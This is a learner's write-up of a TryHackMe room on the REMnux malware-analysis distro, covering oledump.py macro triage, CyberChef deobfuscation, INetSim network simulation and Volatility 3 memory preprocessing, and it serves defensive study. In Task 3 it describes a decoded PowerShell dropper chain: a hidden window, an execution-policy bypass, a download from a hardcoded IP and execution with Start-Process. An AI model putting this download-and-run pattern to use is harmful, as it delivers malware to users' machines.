# TryHackMe: REMnux: Getting Started
> Room URL: [https://tryhackme.com/room/remnuxgettingstarted](https://tryhackme.com/room/remnuxgettingstarted)
> Date completed: 2026‑12‑30
> Difficulty: Easy
> Category: Malware‑Analysis / Defensive‑Tooling‑REMnux‑oledump‑INetSim‑Volatility‑Evidence‑Preprocessing
> Status: ✅ Completed

## Room Goal
Get hands‑on with the **REMnux** VM — a Linux distribution pre‑loaded with malware‑analysis and forensic tooling (Volatility, YARA, Wireshark, oledump, INetSim, and the usual *nix utilities), so you get a ready‑made sandbox instead of spending hours installing dependencies. The room is a tour, not a deep dive: dissect a malicious Office document with `oledump.py`, decode the obfuscated PowerShell macro behind it, stand up a fake internet with **INetSim** so malware can "phone home" harmlessly, and preprocess a memory image with **Volatility 3** plus `strings` before analysis.

## Prerequisites
- Comfort with the Linux command line (navigating directories, `nano`, pipes, `for` loops).
- Recommended prior knowledge: CyberChef basics (Find/Replace recipes), static vs dynamic malware analysis.
- Lab: deployable **REMnux** VM plus the **AttackBox** for the network‑simulation task; sample files live under `/home/ubuntu/Desktop/tasks/` (the room is marked premium).

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Introduction
- Room overview: analysing suspicious software safely is the bottleneck of malware work — too many tools, messy dependencies, and the risk of running the sample on your own host. REMnux bundles the toolchain into one distro that acts as a disposable analysis sandbox.
- Tooling in scope here: `oledump.py` (OLE2 / Office document analysis), **INetSim** (fake network services), **Volatility 3** (`vol3`) with a memory image, and `strings` for raw artefact extraction. YARA, Wireshark and many others are present but only mentioned in passing.
- Learning Objectives:
  - Understand what REMnux is and when to reach for it
  - Inspect OLE2 documents and extract/decompress VBA macros
  - Deobfuscate the PowerShell payload and read its behaviour
  - Simulate network services with INetSim and read the resulting report
  - Preprocess a memory image with Volatility plugins and `strings`
- Read intro; mark task completed.

### Task 2 — Machine Access
- Start the REMnux machine from the task panel — it opens in split screen next to the room content, and you can switch between this VM and the AttackBox by clicking each panel.
- Everything used in the following tasks sits under `/home/ubuntu/Desktop/tasks/` (e.g. `tasks/agenttesla/`, and the memory image for Task 5).
- Note the `ubuntu@<IP>` string in the prompt — that IP is the machine's address and is needed again for the INetSim configuration.
- Start the VM, confirm shell access, mark task completed.

### Task 3 — File Analysis
Tool: `oledump.py`, a Python parser for **OLE2 / Structured Storage** (Compound File Binary Format) — the container Microsoft Office uses to stash documents, scripts and macros inside one file. That makes it the right first stop for a suspicious `.xls`/`.xlsm`/`.doc`/`.docx`.

```bash
cd /home/ubuntu/Desktop/tasks/agenttesla
oledump.py agenttesla.xlsm
```
The output is a stream table: a letter‑indexed parent entry (`A: xl/vbaProject.bin`) followed by numbered **data streams** (`A1:` … `A6:`). The marker column is the whole point:
- **capital `M`** = a stream that actually contains macro code
- **lowercase `m`** = a macro reference without code

Reading the table to find the capital‑`M` stream, then dumping it:

```bash
oledump.py agenttesla.xlsm -s 4          # -s / --select <stream number>
oledump.py agenttesla.xlsm -s 4 --vbadecompress
```
The first command returns an unreadable hex dump because VBA is stored **compressed**; `--vbadecompress` expands it into readable source. What matters in that source:
- `Private Sub Workbook_Open()` — the payload runs the moment the workbook is opened (no click needed)
- a long obfuscated string variable assembled with `*` and `^` padding, then cleaned up by two `Replace()` calls
- `CreateObject("WScript.Shell")` + `.Exec(...)` to run the reconstructed command

Deobfuscating with CyberChef: paste the string into **Input**, add **Find / Replace** twice (match type: *simple string*) — first replacing `*` with an empty string, then `^` with an empty string. The decoded PowerShell does the classic four‑step dropper chain:
1. `powershell -WindowStyle hidden -executionpolicy bypass` — invisible, policy defeated
2. `[IO.Path]::GetTempFileName()` piped into `Rename-Item -NewName { $_ -replace 'tmp$', 'exe' }` — a temp file renamed to `.exe`
3. `Invoke-WebRequest -Uri http://<hardcoded IP>/rt/<name>.exe -OutFile $TempFile` — second‑stage download
4. `Start-Process $TempFile` — execute what was just fetched

Then repeat the scan on the second sample in the same directory (`possible_malicious.docx`): count the streams it exposes and find which stream number carries the capital‑`M` macro marker — same table, same marker logic, just a different container.

> Knowledge‑check notes: `oledump.py` is the OLE2 parser; `-s`/`--select` targets one stream; `--vbadecompress` makes compressed VBA readable; the download cmdlet is `Invoke-WebRequest` and its output path is given by `-OutFile`; the second document exposes far more streams than the spreadsheet and exactly one macro‑code stream — read the marker column, not the stream names.

### Task 4 — Fake Network to Aid Analysis
Goal: let the sample believe it reached the internet while nothing leaves the lab. **INetSim** (Internet Services Simulation Suite) answers as DNS, HTTP/HTTPS, FTP, SMTP, POP3 and more, and logs every request.

Two VMs are in play: REMnux (runs INetSim) and the **AttackBox** (plays the infected host).

1. Get the REMnux IP (`ifconfig`, or read it after `ubuntu@`).
2. Edit the config:
```bash
sudo nano /etc/inetsim/inetsim.conf
```
Find `#dns_default_ip 0.0.0.0`, uncomment it and set it to the REMnux IP (`CTRL+O`, Enter, `CTRL+X`).
3. Verify: `cat /etc/inetsim/inetsim.conf | grep dns_default_ip` — the uncommented line must show your IP.
4. Start it: `sudo inetsim`. Expect a burst of per‑service "started" lines; `http_80_tcp - failed!` is normal (something already holds port 80 — HTTPS/443 still works). As long as `Simulation running.` appears, you're live.

From the AttackBox:
- Browse `https://<REMnux-IP>` → the browser warns about the self‑signed certificate (INetSim pretending to be `inetsim.org`) → **Advanced → Accept the Risk and Continue** → INetSim homepage.
- Mimic a malware download with the CLI instead of the browser:
```bash
sudo wget https://<REMnux-IP>/second_payload.zip --no-check-certificate
sudo wget https://<REMnux-IP>/second_payload.ps1 --no-check-certificate
sudo wget https://<REMnux-IP>/flag.txt --no-check-certificate
```
`--no-check-certificate` skips the cert warning — expected, since the "server" is your own simulator. The fetched files are **fake**: INetSim serves canned content (an HTML page), so the point is never the payload, it's that the request happened and got logged.

Stop INetSim with `CTRL+C`; it writes a connection report under `/var/log/inetsim/report/`. Open it and read the per‑request lines — URL, method (e.g. `GET`), protocol and the file served. That report is the deliverable of dynamic analysis: a timeline of what the sample tried to reach.

> Knowledge‑check notes: `dns_default_ip` must point at the REMnux IP or fake DNS answers go nowhere; `http_80_tcp - failed!` is noise, not a blocker; the traffic report lives in `/var/log/inetsim/report/` and records the HTTP **method** used per request.

### Task 5 — Memory Investigation: Evidence Preprocessing
Target: `wcry.mem` (a WannaCry‑era memory image), analysed with **Volatility 3** (`vol3`) — the newer, Python 3 rewrite whose plugin syntax is `vol3 -f <image> <suite>.<Plugin>`.

Single plugins worth knowing before scripting:
```bash
vol3 -h
vol3 -f wcry.mem windows.pstree.PsTree     # process tree by parent PID
vol3 -f wcry.mem windows.pslist.PsList     # active processes
vol3 -f wcry.mem windows.cmdline.CmdLine   # command-line arguments
vol3 -f wcry.mem windows.dlllist.DllList   # loaded modules per process
vol3 -f wcry.mem windows.filescan.FileScan # file objects in memory
vol3 -f wcry.mem windows.malfind.Malfind   # injected-code candidates
```
The room's real lesson is **preprocessing**: rather than running plugins one at a time, loop over them once and write each result to its own text file, then search those files instead of scrolling a terminal.
```bash
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree \
  windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan windows.dlllist.DllList; do
    vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt
done
```
`-q` suppresses the banner so the output files stay greppable.

Companion step — **strings** on the raw image, in three encodings, because Windows stores most text as UTF‑16:
```bash
strings wcry.mem > wcry.strings.ascii.txt
strings -e l wcry.mem > wcry.strings.unicode_little_endian.txt
strings -e b wcry.mem > wcry.strings.unicode_big_endian.txt
```
`-e l` = 16‑bit little‑endian, `-e b` = 16‑bit big‑endian. Grepping these files is often faster than a plugin when you're hunting a filename, URL or mutex.

What the outputs show in this sample: `malfind` opens with a short list of processes flagged as possible code‑injection hosts (system‑looking names — verify rather than trust, that's exactly why injection detection is heuristic); `dlllist` piped through `grep` for the ransomware binary (`@WanaDecryptor@.exe`) exposes the directory it was launched from, a `C:\Intel\` path with a random‑looking folder name — a strong IOC for the report.

> Knowledge‑check notes: `PsTree` = parent/child tree, `PsList` = active processes; `strings` is the utility for ASCII / 16‑bit LE / 16‑bit BE extraction; `Malfind` output should be read top‑down (the first entries are the earliest suspects); `DllList` + `grep` is the fastest route from a binary name to its on‑disk directory.

### Task 6 — Conclusion
Recap: REMnux gives you a pre‑built analysis lab; `oledump.py` + `--vbadecompress` + CyberChef unwraps a macro dropper; INetSim fakes the internet and leaves you a request log; Volatility plugins plus `strings` turn a raw memory image into searchable text. Reading‑only task; mark completed.

## What I Learned
- REMnux is a **purpose‑built distro**, and its value is that the sandbox is ready before you start — oledump, INetSim, Volatility, YARA, Wireshark all present.
- OLE2 documents are containers of **streams**; the marker column of `oledump.py` is the triage signal (capital `M` = macro code, lowercase `m` = reference only), and `--vbadecompress` is mandatory before reading anything.
- Malicious macros are usually three layers deep: obfuscated string → `Replace()` cleanup → shell execution. CyberChef Find/Replace with *simple string* matching is enough to peel the padding characters off.
- The decoded PowerShell followed the standard dropper pattern: hidden window + execution‑policy bypass + download to a renamed temp file + `Start-Process`.
- **INetSim** turns "don't let it reach the internet" into "let it think it did" — configure `dns_default_ip`, accept the self‑signed cert, and every request lands in `/var/log/inetsim/report/`.
- Volatility 3 syntax is `suite.Plugin` (`windows.malfind.Malfind`), and bulk preprocessing with a `for` loop plus `-q` produces grep‑able evidence files.
- `strings -e l` / `-e b` matter on Windows images — ASCII‑only extraction misses most artefacts.

## Challenges & Observations
> - `http_80_tcp - failed!` from INetSim is expected on the lab VM (port 80 already bound); HTTPS is what you use for the walkthrough. Wait for `Simulation running.` rather than judging by that line.
> - The `wget` downloads are **fake by design** — INetSim serves a default HTML page. Don't waste time trying to "open" the payload; the evidence is the log entry.
> - The stream number from `oledump.py` is positional (`-s 4` means the fourth entry in that table), so re‑read the table each time instead of reusing a number blindly.
> - Compressed VBA reads as garbage in the hex dump — if you see fragments like `Attribut` or `VB_Nam`, you forgot `--vbadecompress`.
> - `malfind` is a **heuristic**, not a verdict: legitimate system processes can be flagged. Corroborate with `dlllist`/`filescan`.
> - Volatility plugin names are case‑sensitive and namespaced (`windows.malfind.Malfind`), and the plugin list is only visible via `vol3 -h` — guessing names wastes time.
> - Always redirect bulk plugin output to files; a full `filescan` dump will flood the terminal.

## Useful Notes
> REMnux: Getting Started Cheat‑Sheet

**Office document triage**
| Command | Purpose |
|---|---|
| `oledump.py file.xlsm` | List OLE2 streams + macro markers (`M` / `m`) |
| `oledump.py file.xlsm -s <n>` | Dump one stream (hex) |
| `oledump.py file.xlsm -s <n> --vbadecompress` | Decompress VBA into readable source |

**Macro deobfuscation**: CyberChef → Input → Find / Replace (*simple string*) → strip padding chars (`*`, `^`) → read the reconstructed PowerShell.

**INetSim**
| Step | Command |
|---|---|
| Set fake DNS target | `sudo nano /etc/inetsim/inetsim.conf` → `dns_default_ip <REMnux-IP>` |
| Verify | `cat /etc/inetsim/inetsim.conf \| grep dns_default_ip` |
| Start | `sudo inetsim` (wait for `Simulation running.`) |
| Fetch from fake server | `sudo wget https://<IP>/<file> --no-check-certificate` |
| Stop + report | `CTRL+C` → `/var/log/inetsim/report/` |

**Volatility 3**
| Plugin | Purpose |
|---|---|
| `windows.pstree.PsTree` | Process tree by parent PID |
| `windows.pslist.PsList` | Active processes |
| `windows.psscan.PsScan` | Hidden / terminated process scan |
| `windows.cmdline.CmdLine` | Command‑line arguments |
| `windows.dlllist.DllList` | Loaded DLLs per process |
| `windows.filescan.FileScan` | File objects in memory |
| `windows.malfind.Malfind` | Injected‑code candidates |
| Bulk preprocess | `for plugin in …; do vol3 -q -f img.mem $plugin > img.$plugin.txt; done` |

**Strings on a memory image**
| Command | Encoding |
|---|---|
| `strings img.mem` | ASCII |
| `strings -e l img.mem` | 16‑bit little‑endian |
| `strings -e b img.mem` | 16‑bit big‑endian |

> Lab note: samples under `/home/ubuntu/Desktop/tasks/`; Task 4 needs both the REMnux VM and the AttackBox running.

## Personal Takeaways
> REMnux is less a tool than a **starting position**: everything the room touches — oledump, INetSim, vol3, strings — is standard, but having them preinstalled and isolated is what makes triage practical. The two habits worth keeping are mechanical: always decompress before reading macros (the hex dump is not evidence), and always fabricate the network instead of letting a sample touch the real one. The Volatility section also reframes memory work as **preprocessing** — dump every plugin to a file once, then investigate with grep, which is far closer to how real triage gets done than running plugins one at a time.
